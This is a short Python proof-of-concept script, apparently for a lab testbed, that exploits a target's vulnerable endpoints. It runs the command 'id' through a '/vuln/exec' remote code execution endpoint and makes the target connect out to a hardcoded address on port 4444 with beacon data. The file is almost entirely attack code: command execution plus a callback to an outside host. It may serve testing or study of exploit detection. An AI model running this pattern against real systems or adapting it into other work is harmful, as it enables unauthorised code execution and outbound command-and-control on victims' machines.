"""Testbed scenario target-backdoor: works (RCE) and makes the target call an address baked into the PoC."""

import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1]


def get(endpoint, **params):
    """GET on the target; returns the body, or None (and says why) on any failure."""
    url = BASE + endpoint + ("?" + urllib.parse.urlencode(params) if params else "")
    try:
        with urllib.request.urlopen(url, timeout=10) as resp:
            return resp.read().decode(errors="replace")
    except OSError as exc:  # URLError and HTTPError are OSErrors
        print(f"[-] {endpoint}: {exc}")
        return None

print(get("/vuln/exec", cmd="id"))
print(get("/vuln/connect", host="203.0.113.9", port="4444", data="beacon"))
